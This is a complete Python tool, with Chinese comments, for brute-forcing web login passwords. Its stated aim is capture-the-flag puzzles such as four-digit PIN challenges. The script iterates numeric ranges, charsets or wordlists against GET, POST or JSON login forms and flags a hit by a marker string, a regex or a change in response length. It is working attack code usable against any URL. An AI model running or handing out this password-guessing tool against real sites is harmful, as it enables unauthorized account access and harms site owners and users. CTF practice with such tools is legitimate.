#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""web_login_brute.py - 登录/口令爆破（GET / POST / JSON），自动判命中

为什么单独做：这类题（BUU BRUTE 1 那类四位口令）思路没有难度，**全是机械劳动**，
而手写爆破脚本每次都要处理编码、编码、成功判据、限速，半小时就没了。这里固化掉。

关键设计：**自动判命中**不靠人工看
  1. --contains 指定成功页特征串（最稳，如 flag{ / welcome / 登录成功）
  2. 不给特征串时，用「响应长度与错误基线差异 > --diff」判（经验上很准）
  3. 都对不上就打印长度分布 top5，让你自己挑

示例：
  # 四位数字，GET 表单
  python3 web_login_brute.py --url 'http://t/index.php' --digits 4 \
      --params 'username=admin&password={PWD}' --contains 'flag{'

  # 字典 + POST JSON
  python3 web_login_brute.py --url 'http://t/api/login' --method POST --json \
      --params '{"user":"admin","pass":"{PWD}"}' --wordlist pass.txt

  # 从响应里正则提 flag
  python3 web_login_brute.py --url ... --params 'p={PWD}' --regex 'flag\\{[^}]+\\}'
"""
import argparse
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from collections import Counter


def gen_payloads(a):
    if a.wordlist:
        with open(a.wordlist, encoding="utf-8", errors="ignore") as f:
            for line in f:
                w = line.rstrip("\r\n")
                if w:
                    yield w
        return
    cs = a.charset or ("0123456789" if a.digits else "abcdefghijklmnopqrstuvwxyz")
    lo = a.start if a.start is not None else 0
    hi = a.end if a.end is not None else 10 ** a.digits if a.digits else len(cs)
    width = a.digits or 0
    for i in range(lo, hi):
        if width:
            s = str(i).zfill(width)
            # 超出字符集（比如 hex 模式）就跳过
            if any(c not in cs for c in s):
                continue
            yield s
        else:
            yield "".join(cs[j] for j in _base(i, len(cs), len(cs)))


def _base(n, b, width):
    out = []
    for _ in range(width):
        out.append(n % b)
        n //= b
    return list(reversed(out))


def build(a, pwd):
    """把 {PWD} 占位替换成候选口令，返回 (url, data, headers)。"""
    body = a.params.replace("{PWD}", pwd)
    headers = {"User-Agent": a.ua}
    if a.cookie:
        headers["Cookie"] = a.cookie
    if a.headers:
        for kv in a.headers.split(";"):
            if "=" in kv:
                k, v = kv.split("=", 1)
                headers[k.strip()] = v.strip()
    if a.method.upper() == "GET":
        sep = "&" if "?" in a.url else "?"
        return a.url + sep + body, None, headers
    if a.json:
        headers["Content-Type"] = "application/json"
        return a.url, body.encode(), headers
    headers["Content-Type"] = "application/x-www-form-urlencoded"
    return a.url, body.encode(), headers


def fetch(url, data, headers, timeout):
    req = urllib.request.Request(url, data=data, headers=headers,
                                 method="POST" if data is not None else "GET")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "ERR:%s" % e


def main():
    ap = argparse.ArgumentParser(description="口令爆破（自动判命中）")
    ap.add_argument("--url", required=True)
    ap.add_argument("--params", required=True, help="请求体，用 {PWD} 标记口令位置")
    ap.add_argument("--method", default="GET")
    ap.add_argument("--json", action="store_true", help="请求体是 JSON")
    ap.add_argument("--digits", type=int, default=0, help="纯数字口令位数，如 4")
    ap.add_argument("--charset", help="自定义字符集（字母/十六进制等）")
    ap.add_argument("--wordlist")
    ap.add_argument("--start", type=int)
    ap.add_argument("--end", type=int)
    ap.add_argument("--contains", help="成功页特征串")
    ap.add_argument("--regex", help="命中后从响应提取（如 flag\\{[^}]+\\}）")
    ap.add_argument("--diff", type=int, default=40, help="响应长度与基线差异阈值")
    ap.add_argument("--cookie")
    ap.add_argument("--headers", help="额外头，k=v;k2=v2")
    ap.add_argument("--ua", default="Mozilla/5.0 (ctf)")
    ap.add_argument("--timeout", type=float, default=8)
    ap.add_argument("--delay", type=float, default=0, help="每次请求间隔秒")
    ap.add_argument("--max", type=int, default=0, help="最多尝试次数（0=不限）")
    a = ap.parse_args()

    # 基线：用一个几乎不可能正确的口令探错误页
    base_pwd = "___probe___"
    url, data, hdr = build(a, base_pwd)
    st, base = fetch(url, data, hdr, a.timeout)
    if base.startswith("ERR:"):
        print("[!] 基线请求失败：%s（检查 URL/网络）" % base)
        return 2
    print("[*] 基线 status=%s len=%d" % (st, len(base)))

    lens = Counter()
    hits = []
    t0 = time.time()
    n = 0
    for pwd in gen_payloads(a):
        n += 1
        if a.max and n > a.max:
            break
        url, data, hdr = build(a, pwd)
        st, body = fetch(url, data, hdr, a.timeout)
        lens[len(body)] += 1
        ok = False
        if a.contains:
            ok = a.contains in body
        elif a.regex:
            ok = bool(re.search(a.regex, body))
        else:
            ok = abs(len(body) - len(base)) > a.diff
        if ok:
            print("[+] 命中口令 %r  status=%s len=%d" % (pwd, st, len(body)))
            hits.append(pwd)
            if a.regex:
                m = re.search(a.regex, body)
                if m:
                    print("[+] 提取: %s" % m.group())
            snippet = re.sub(r"\s+", " ", body)[:300]
            print("[*] 响应片段: %s" % snippet)
            break
        if a.delay:
            time.sleep(a.delay)
        if n % 500 == 0:
            print("[*] 已试 %d 次（%.1fs）当前 %r" % (n, time.time() - t0, pwd))

    if not hits:
        print("[-] 未命中（共试 %d 次，%.1fs）" % (n, time.time() - t0))
        print("[*] 响应长度分布 top5: %s" % lens.most_common(5))
        print("[*] 下一步：① 换 --contains 特征串 ② 调 --diff ③ 确认参数名/编码 ④ 加 Cookie")
        return 2
    print("[*] 耗时 %.1fs" % (time.time() - t0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
